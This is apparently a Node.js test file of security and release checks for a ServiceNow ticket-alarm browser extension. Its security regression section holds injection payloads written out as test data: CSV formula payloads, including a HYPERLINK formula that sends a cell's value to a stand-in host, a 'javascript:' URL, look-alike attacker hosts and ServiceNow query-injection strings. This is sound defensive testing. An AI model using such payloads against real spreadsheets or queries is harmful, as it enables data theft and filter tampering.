import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import vm from 'node:vm';

const root = process.cwd();
const read = (file) => readFileSync(join(root, file), 'utf8');
const chromiumManifest = JSON.parse(read('src/extension/manifests/chromium.json'));
const firefoxManifest = JSON.parse(read('src/extension/manifests/firefox.json'));
const pkg = JSON.parse(read('package.json'));
const background = read('src/extension/common/background.js');
const popup = read('src/extension/common/popup.js');
const popupHtml = read('src/extension/common/popup.html');
const readme = read('README.md');
const releaseNotes = read('RELEASE_NOTES.md');
const plan = read('plan.md');
const privacyPolicy = read('publishing/privacy-policy/index.html');

for (const manifest of [chromiumManifest, firefoxManifest]) {
  assert.match(manifest.version, /^\d+\.\d+\.\d+$/, 'Manifest version must use SemVer.');
  assert.equal(manifest.version, pkg.version, 'Every manifest version must match package.json.');
  assert.equal(manifest.manifest_version, 3, 'This project requires Manifest V3.');
  assert.equal(manifest.action.default_popup, 'popup.html', 'The expected popup must remain configured.');
  assert(!('host_permissions' in manifest), 'No ServiceNow URL may be hardcoded in the package manifest.');
  assert.deepEqual(manifest.optional_host_permissions, ['https://*.service-now.com/*'], 'Host access must be limited to ServiceNow instances and require an explicit runtime permission grant.');
  for (const permission of ['alarms', 'notifications', 'scripting', 'storage', 'tabs']) {
    assert(manifest.permissions.includes(permission), `Missing required permission: ${permission}`);
  }
}
assert.equal(chromiumManifest.background.service_worker, 'background.js', 'Chromium must use the MV3 service worker.');
assert(chromiumManifest.permissions.includes('offscreen'), 'Chromium requires the offscreen audio permission.');
assert.deepEqual(firefoxManifest.background.scripts, ['audio.js', 'background.js'], 'Firefox must use the background-page audio fallback.');
assert(!firefoxManifest.permissions.includes('offscreen'), 'Firefox package must not request Chromium-only offscreen permission.');
assert(firefoxManifest.browser_specific_settings?.gecko?.id, 'Firefox requires a Gecko application id.');
assert.deepEqual(firefoxManifest.browser_specific_settings.gecko.data_collection_permissions?.required, ['none'], 'Firefox (AMO) requires the data_collection_permissions declaration; the extension transmits no data to the developer or third parties.');

for (const file of [
  'src/extension/common/background.js', 'src/extension/common/audio.js', 'src/extension/common/popup.html',
  'src/extension/common/popup.js', 'src/extension/common/offscreen.html', 'src/extension/common/offscreen.js',
  'src/extension/manifests/chromium.json', 'src/extension/manifests/firefox.json',
  'scripts/build.mjs', 'scripts/package.ps1', 'scripts/create_publishing_guide.py', 'README.md', 'RELEASE_NOTES.md', 'plan.md',
  'publishing/PUBLISHING_ASSETS.md', 'publishing/privacy-policy/index.html', 'publishing/ServiceNow-Ticket-Alarm-Store-Submission-Package.docx',
  'publishing/ServiceNow-Ticket-Alarm-Store-Submission-Package.pdf',
  'publishing/assets/01-configure-instance.png', 'publishing/assets/02-monitoring-status.png', 'publishing/assets/03-alert-history.png'
]) {
  assert(existsSync(join(root, file)), `Required project file is missing: ${file}`);
}
assert.match(background, /MAX_HISTORY_ITEMS = 500/, 'Alarm history retention must remain bounded.');
assert.match(background, /MAX_HISTORY_DESCRIPTION_CHARS = 4000/, 'Stored descriptions must remain size-bounded.');
assert.match(background, /could not save triggered-ticket history/, 'History failures must not stop the alarm path.');
assert.match(background, /setAccessLevel\(\{ accessLevel: 'TRUSTED_CONTEXTS' \}\)/, 'Extension storage must be restricted to trusted contexts.');
assert.match(background, /supportsOffscreenAudio/, 'Cross-browser audio capability detection must remain present.');
assert.match(background, /fallbackAudio/, 'Firefox-compatible background-page audio fallback must remain present.');
assert.match(background, /REFRESH_ALARM/, 'Configurable page refresh scheduling must remain present.');
assert.doesNotMatch(background, /secsupportprd\.service-now\.com/, 'The prior ServiceNow URL must not remain in source.');
assert.match(background, /normalizeServiceNowBase/, 'The ServiceNow URL must be validated before use.');
assert.match(background, /const DEFAULT_GROUPS = \[\];/, 'No assignment group may be preset in the background code.');
assert.match(popup, /const DEFAULT_GROUPS = \[\];/, 'No assignment group may be preset in the popup.');
assert.match(popup, /Click Edit URL/, 'A missing URL must require explicit user configuration.');
assert.match(background, /serviceNowBase\}\/\*/, 'Ticket requests must target the configured ServiceNow origin.');
assert.match(popup, /chrome\.permissions\.request/, 'A new ServiceNow origin must be approved through a browser permission prompt.');
assert.match(popupHtml, /id="serviceNowUrlInput"/, 'The popup must expose the configurable ServiceNow URL field.');
assert.match(background, /function buildUrl\(/, 'The incident query builder must remain a top-level function (tested behaviourally below).');
assert.match(popupHtml, /id="refreshCountdown"/, 'The refresh countdown must be available in the popup.');
assert.match(popup, /chrome\.alarms\.get\(REFRESH_ALARM\)/, 'Countdown must use Chrome alarm scheduling rather than a background timer.');
assert.match(popup, /descriptionTruncated/, 'The popup must disclose a truncated stored description.');
assert.match(readme, /## Browser support and packages/, 'README must document browser packages.');
assert.match(readme, /## Security and data handling/, 'README must document security and data handling.');
assert.match(releaseNotes, /## Security & Vulnerability Assessment — Summary/, 'Release notes must contain the security assessment summary.');
assert.match(plan, /## Data storage and migrations/, 'The project plan must document storage and migrations.');
assert.match(privacyPolicy, /name="policy-status" content="draft"/, 'The privacy policy must remain clearly marked draft until contact and hosting are finalized.');
assert.match(privacyPolicy, /4,000 characters/, 'The privacy policy must disclose Description limits.');
assert.match(privacyPolicy, /not sent to the Extension developer/, 'The privacy policy must accurately disclose sharing.');
assert.match(privacyPolicy, /PUBLIC SUPPORT EMAIL - TO BE CONFIRMED/, 'The unresolved support contact must remain explicit until confirmed.');
assert.match(privacyPolicy, /logs and stores visitor IP addresses/, 'The policy must disclose hosting-provider visitor data if GitHub Pages is used.');
{
  const publicPolicy = read('privacy.html');
  assert.equal(read('publishing/privacy-policy/privacy.html'), publicPolicy, 'The two public privacy.html copies must stay identical.');
  for (const [name, page] of [['index.html', privacyPolicy], ['privacy.html', publicPolicy]]) {
    assert.match(page, /\.service-now\.com/, `${name} must state that access is limited to ServiceNow cloud instances.`);
    assert.match(page, /Edge/, `${name} must cover Microsoft Edge.`);
    assert.match(page, /Chrome/, `${name} must cover Google Chrome.`);
    assert.match(page, /Firefox/, `${name} must cover Mozilla Firefox.`);
  }
  assert.doesNotMatch(publicPolicy, /name="policy-status" content="draft"/, 'The short public page is the published version and must not be marked draft.');
}
assert.match(readme, /## Publishing assets/, 'README must document publishing assets.');
assert.match(read('publishing/PUBLISHING_ASSETS.md'), /Mandatory update rule/, 'Marketplace assets must have a mandatory update policy.');

// Version 1.8.3 regression contracts.
assert.doesNotMatch(background, /iconUrl: 'icon128\.png'/, 'Notification icons must use the packaged icons/ path, not a file that is not shipped.');
assert.match(background, /iconUrl: 'icons\/light\/icon128\.png'/, 'Notifications must reference the packaged icon.');
assert.doesNotMatch(background, /tab\.url\.startsWith\(serviceNowBase\)/, 'Tab URLs must be compared by exact origin, not by string prefix.');
assert.match(background, /isServiceNowUrl\(tab\.url, serviceNowBase\)/, 'Post-refresh polling must use the exact-origin comparison.');
assert.match(background, /function onlyStrings/, 'Stored company/group lists must be sanitised before use.');
assert.match(popup, /function onlyStrings/, 'The popup must sanitise stored company/group lists before rendering.');
assert.match(popup, /if \(!serviceNowUrlEditing\) \$\('serviceNowUrlInput'\)\.value/, 'Re-rendering must not overwrite a URL being edited.');
assert.doesNotMatch(popup, /innerHTML|insertAdjacentHTML|outerHTML|document\.write|eval\(/, 'The popup must never render stored data as HTML or execute dynamic code.');
assert.doesNotMatch(background, /innerHTML|eval\(|new Function|importScripts\(\s*['"]https?:/, 'Background code must not execute dynamic or remote code.');
for (const manifest of [chromiumManifest, firefoxManifest]) {
  assert(!JSON.stringify(manifest).includes('http://'), 'Manifests must not reference cleartext HTTP.');
  assert(!('content_scripts' in manifest), 'No content scripts are expected; storage hardening assumes none.');
  assert(!('externally_connectable' in manifest), 'The extension must not accept messages from web pages.');
  assert(!('content_security_policy' in manifest), 'Do not weaken the default extension CSP.');
}
for (const manifest of [chromiumManifest, firefoxManifest]) {
  for (const icon of Object.values(manifest.icons)) {
    assert(existsSync(join(root, 'src/extension/common', icon)), `Manifest icon is missing from source: ${icon}`);
  }
}
assert(existsSync(join(root, 'src/extension/common/icons/light/icon128.png')), 'The notification icon file must exist in the package.');

// Documentation must stay synchronised with the package version.
assert.match(readme, new RegExp(`\\*\\*Current version:\\*\\* ${pkg.version.replaceAll('.', '\\.')}`), 'README current version must match package.json.');
assert.match(plan, new RegExp(`\\*\\*Current version:\\*\\* ${pkg.version.replaceAll('.', '\\.')}`), 'plan.md current version must match package.json.');
assert.match(releaseNotes, new RegExp(`^## ${pkg.version.replaceAll('.', '\\.')} — `, 'm'), 'RELEASE_NOTES.md must have a section for the current version.');
assert.match(readme, new RegExp(`ServiceNow-Ticket-Alarm-${pkg.version.replaceAll('.', '\\.')}-chrome-edge\\.zip`), 'README package names must use the current version.');
assert.match(readme, new RegExp(`ServiceNow-Ticket-Alarm-${pkg.version.replaceAll('.', '\\.')}-firefox\\.xpi`), 'README package names must use the current version.');
assert.match(releaseNotes, /### Database updates and migrations/, 'Release notes must record database/migration status.');
assert.match(plan, /### Migration history to date/, 'plan.md must keep the migration history.');

assert.doesNotMatch(read('scripts/package.ps1'), /Compress-Archive/, 'Packaging must not use Compress-Archive (backslash entry names, rejects .xpi).');

// Behavioural checks: run the real functions from source in an isolated context.
function extractFunction(source, name) {
  let start = source.indexOf(`function ${name}(`);
  assert(start >= 0, `Function ${name} not found.`);
  if (source.slice(Math.max(0, start - 6), start) === 'async ') start -= 6;
  let depth = 0;
  for (let i = source.indexOf('{', start); i < source.length; i++) {
    if (source[i] === '{') depth++;
    if (source[i] === '}' && --depth === 0) return source.slice(start, i + 1);
  }
  throw new Error(`Unterminated function ${name}.`);
}
const sandbox = { URL };
vm.createContext(sandbox);
vm.runInContext(
  ['normalizeServiceNowBase', 'isServiceNowUrl', 'onlyStrings'].map((n) => extractFunction(background, n)).join('\n'),
  sandbox
);
const { normalizeServiceNowBase, isServiceNowUrl, onlyStrings } = sandbox;
assert.equal(normalizeServiceNowBase('https://example.service-now.com'), 'https://example.service-now.com');
assert.equal(normalizeServiceNowBase('https://example.service-now.com/'), 'https://example.service-now.com');
for (const bad of ['http://example.service-now.com', 'https://u:p@example.service-now.com', 'https://example.service-now.com/path', 'https://example.service-now.com/?a=1', 'https://example.service-now.com/#x', 'javascript:alert(1)', '', null, undefined,
  'https://example.com', 'https://service-now.com', 'https://evilservice-now.com', 'https://example.service-now.com.evil.test']) {
  assert.equal(normalizeServiceNowBase(bad), null, `URL must be rejected: ${bad}`);
}
assert.equal(isServiceNowUrl('https://example.service-now.com/now/nav/ui', 'https://example.service-now.com'), true);
assert.equal(isServiceNowUrl('https://example.service-now.com.evil.test/', 'https://example.service-now.com'), false, 'Look-alike host must not match.');
assert.equal(isServiceNowUrl('https://example.service-now.com@evil.test/', 'https://example.service-now.com'), false, 'Userinfo trick must not match.');
assert.equal(isServiceNowUrl('not a url', 'https://example.service-now.com'), false);
assert.deepEqual(Array.from(onlyStrings(['Acme', 7, null, '  ', { a: 1 }, 'Beta'])), ['Acme', 'Beta']);

// Version 1.8.4: the refresh alarm must survive service-worker restarts, and discarded tabs must be restored.
{
  const calls = { create: 0, clear: 0 };
  const alarmStore = new Map();
  const ctx = {
    chrome: {
      alarms: {
        get: async (name) => alarmStore.get(name),
        clear: async (name) => { calls.clear++; alarmStore.delete(name); },
        create: async (name, info) => { calls.create++; alarmStore.set(name, { name, ...info }); }
      }
    },
    minutes: 0
  };
  vm.createContext(ctx);
  vm.runInContext(
    `const REFRESH_ALARM = 'sn_refresh'; async function getPageRefreshMinutes() { return minutes; }\n` +
    `${extractFunction(background, 'ensureRefreshAlarm')}\n${extractFunction(background, 'isDiscardedTab')}`,
    ctx
  );
  const reset = () => { calls.create = 0; calls.clear = 0; };

  ctx.minutes = 30;
  await ctx.ensureRefreshAlarm();
  assert.deepEqual({ ...calls }, { create: 1, clear: 1 }, 'First start must create the refresh alarm.');
  reset();
  for (let restart = 0; restart < 5; restart++) await ctx.ensureRefreshAlarm();
  assert.deepEqual({ ...calls }, { create: 0, clear: 0 }, 'Service-worker restarts must NOT reset an unchanged refresh schedule.');
  ctx.minutes = 15;
  await ctx.ensureRefreshAlarm();
  assert.equal(alarmStore.get('sn_refresh').periodInMinutes, 15, 'A changed interval must reschedule the alarm.');
  reset();
  ctx.minutes = 0;
  await ctx.ensureRefreshAlarm();
  assert.equal(alarmStore.has('sn_refresh'), false, 'Disabling refresh must remove the alarm.');
  reset();
  await ctx.ensureRefreshAlarm();
  assert.deepEqual({ ...calls }, { create: 0, clear: 0 }, 'Disabled refresh must not touch alarms.');

  assert.equal(ctx.isDiscardedTab({ discarded: true }), true);
  assert.equal(ctx.isDiscardedTab({ status: 'unloaded' }), true);
  assert.equal(ctx.isDiscardedTab({ status: 'complete', discarded: false }), false);
  assert.equal(ctx.isDiscardedTab(undefined), false);
}
{
  const tctx = { setTimeout, clearTimeout };
  vm.createContext(tctx);
  vm.runInContext(extractFunction(background, 'withTimeout'), tctx);
  await assert.rejects(tctx.withTimeout(new Promise(() => {}), 20, 'timed out'), /timed out/, 'A step that never settles must be rejected so the serial queue cannot stall.');
  assert.equal(await tctx.withTimeout(Promise.resolve('ok'), 1000, 'timed out'), 'ok');
}
// Version 1.10.3 security regressions (SEC-01 CSV injection, SEC-02 query injection, SEC-03 link encoding, SEC-04 handler lookup).
{
  const csvCtx = {};
  vm.createContext(csvCtx);
  vm.runInContext(extractFunction(popup, 'csvCell'), csvCtx);
  for (const payload of ['=1+1', '+SUM(A1)', '-2+3', '@SUM(A1)', '\t=1', '\r=1', '=HYPERLINK("http://example.invalid/?x="&A1,"click")']) {
    const cell = csvCtx.csvCell(payload);
    assert(cell.startsWith('"\''), `SEC-01: a CSV cell starting with a formula character must be neutralised (${JSON.stringify(payload)}).`);
  }
  assert.equal(csvCtx.csvCell('plain text'), '"plain text"', 'SEC-01: ordinary text must be unchanged.');
  assert.equal(csvCtx.csvCell('say "hi"'), '"say ""hi"""', 'CSV quoting must still escape double quotes.');
  assert.equal(csvCtx.csvCell(1767052800000), '"1767052800000"', 'SEC-01: numbers must not gain an apostrophe.');
  assert.equal(csvCtx.csvCell(null), '""');

  for (const [name, source] of [['background.js', background], ['popup.js', popup]]) {
    const ctx = {};
    vm.createContext(ctx);
    vm.runInContext(extractFunction(source, 'onlyStrings'), ctx);
    assert.deepEqual(Array.from(ctx.onlyStrings(['Acme', 'x^ORactive=true', '^NQ', 'Beta'])), ['Acme', 'Beta'], `SEC-02: ${name} must drop filter values containing "^" (query-condition separator).`);
  }
  assert.match(popup, /The \^ character is not allowed in a company name/, 'SEC-02: the popup must reject "^" when adding a company.');
  assert.match(popup, /The \^ character is not allowed in an assignment group name/, 'SEC-02: the popup must reject "^" when adding a group.');
  assert.match(popup, /sysparm_query=number=\$\{encodeURIComponent\(entry\.number\)\}/, 'SEC-03: the incident number must be encoded in the Open-in-ServiceNow link.');
  assert.doesNotMatch(popup, /sysparm_query=number=\$\{entry\.number\}/, 'SEC-03: an unencoded incident number must not be used in a URL.');
  assert.match(background, /Object\.hasOwn\(handlers, request\.action\)/, 'SEC-04: runtime message actions must be looked up as own keys only.');
}
// Version 1.10.2: every configured incident state must match, not just the first. ServiceNow's "^OR" joins only
// the single condition right before it, so evaluate the real query with those semantics.
{
  const qctx = { MAX_NEW_TICKETS: 200 };
  vm.createContext(qctx);
  vm.runInContext(extractFunction(background, 'buildUrl'), qctx);
  const matches = (url, record) => {
    const raw = url.split('sysparm_query=')[1].split('&')[0].replace(/\^ORDERBY(DESC)?[a-z_]+$/, '');
    const groups = [];
    for (const token of raw.split('^')) {
      if (token.startsWith('OR')) groups[groups.length - 1].push(token.slice(2));
      else groups.push([token]);
    }
    const test = (condition) => {
      const [, field, operator, value] = condition.match(/^([a-z_]+)(=|LIKE)(.*)$/);
      const wanted = decodeURIComponent(value).toLowerCase();
      const actual = String(record[field] ?? '').toLowerCase();
      return operator === '=' ? actual === wanted : actual.includes(wanted);
    };
    return groups.every((group) => group.some(test));   // AND of OR-chains
  };
  const base = 'https://example.service-now.com';
  const inc = (state, company = 'Acme Corp', group = 'Network Ops') => ({ incident_state: state, company, assignment_group: group });

  let url = qctx.buildUrl(base, ['1', '2', '3'], ['Acme'], ['Network']);
  for (const state of ['1', '2', '3']) assert(matches(url, inc(state)), `Incident state ${state} must match when several states are configured.`);
  assert(!matches(url, inc('6')), 'A state that is not configured must not match.');
  assert(!matches(url, inc('2', 'Other Corp')), 'Company filter must still apply to every state.');
  assert(!matches(url, inc('2', 'Acme Corp', 'Help Desk')), 'Group filter must still apply to every state.');

  url = qctx.buildUrl(base, ['1', '2'], ['Acme', 'Beta'], ['Network', 'Security']);
  for (const state of ['1', '2']) for (const company of ['Acme Corp', 'Beta Ltd']) for (const group of ['Network Ops', 'Security Desk']) {
    assert(matches(url, inc(state, company, group)), `Combination ${state}/${company}/${group} must match.`);
  }
  assert(!matches(url, inc('2', 'Gamma Inc')), 'An unlisted company must not match.');

  url = qctx.buildUrl(base, ['1', '2'], ['Acme'], []);
  assert(matches(url, inc('2', 'Acme Corp', 'Anything')), 'With no groups configured every group must match.');
  assert(!/assignment_group/.test(url.split('&')[0]), 'No group condition may be sent when no group is configured.');
  assert(matches(qctx.buildUrl(base, ['2'], ['Acme'], ['Network']), inc('2')), 'A single state must still match.');
  assert(url.includes('^ORDERBYDESCopened_at') && url.includes('sysparm_limit=200'), 'Ordering and the result cap must be preserved.');
  assert(!/%5E|%3D/.test(url), 'Query operators must stay literal in the URL.');
  assert(qctx.buildUrl(base, ['1'], ['A&B^C'], []).includes('companyLIKEA%26B%5EC'), 'Values must be individually encoded.');
}
// Version 1.10.1: Firefox rejects Chromium-only notification options; that must never stop the audible alarm.
{
  const created = [];
  const nctx = {
    ALARM_NOTIFICATION_ID: 'sn_alarm',
    console,
    chrome: {
      notifications: {
        create: (id, options) => {
          if ('buttons' in options || 'requireInteraction' in options || 'silent' in options) {
            throw new TypeError('Property "buttons" is unsupported by Firefox');
          }
          created.push(options);
        }
      }
    }
  };
  vm.createContext(nctx);
  vm.runInContext(extractFunction(background, 'showAlarmNotification'), nctx);
  assert.doesNotThrow(() => nctx.showAlarmNotification(['TEST'], true), 'A notification failure must not propagate to the alarm path.');
  assert.equal(created.length, 1, 'Firefox must still get a basic notification.');
  assert.equal(created[0].title, 'Test alarm');
  nctx.chrome.notifications.create = () => { throw new Error('no notifications'); };
  const warn = console.warn; console.warn = () => {};
  assert.doesNotThrow(() => nctx.showAlarmNotification(['TEST'], true), 'Even a total notification failure must not stop the alarm.');
  console.warn = warn;
}
assert.match(background, /withTimeout\(chrome\.scripting\.executeScript/, 'Script injection into the ServiceNow tab must be time-bounded.');
assert.match(background, /reloadTabAndWait\(tab\.id\)/, 'A discarded ServiceNow tab must be restored before polling.');
assert.doesNotMatch(background, /tabs\.find\(t => !t\.discarded\)/, 'Use isDiscardedTab(); tab.discarded alone misses status "unloaded".');

for (const target of ['chromium', 'firefox']) {
  const distManifest = JSON.parse(read(`dist/${target}/manifest.json`));
  assert.equal(distManifest.version, pkg.version, `${target} build artifact version mismatch.`);
  assert(existsSync(join(root, 'dist', target, 'background.js')), `${target} build lacks background.js.`);
  assert(existsSync(join(root, 'dist', target, 'popup.html')), `${target} build lacks popup.html.`);
}

console.log(`Project contract checks passed for v${pkg.version}.`);
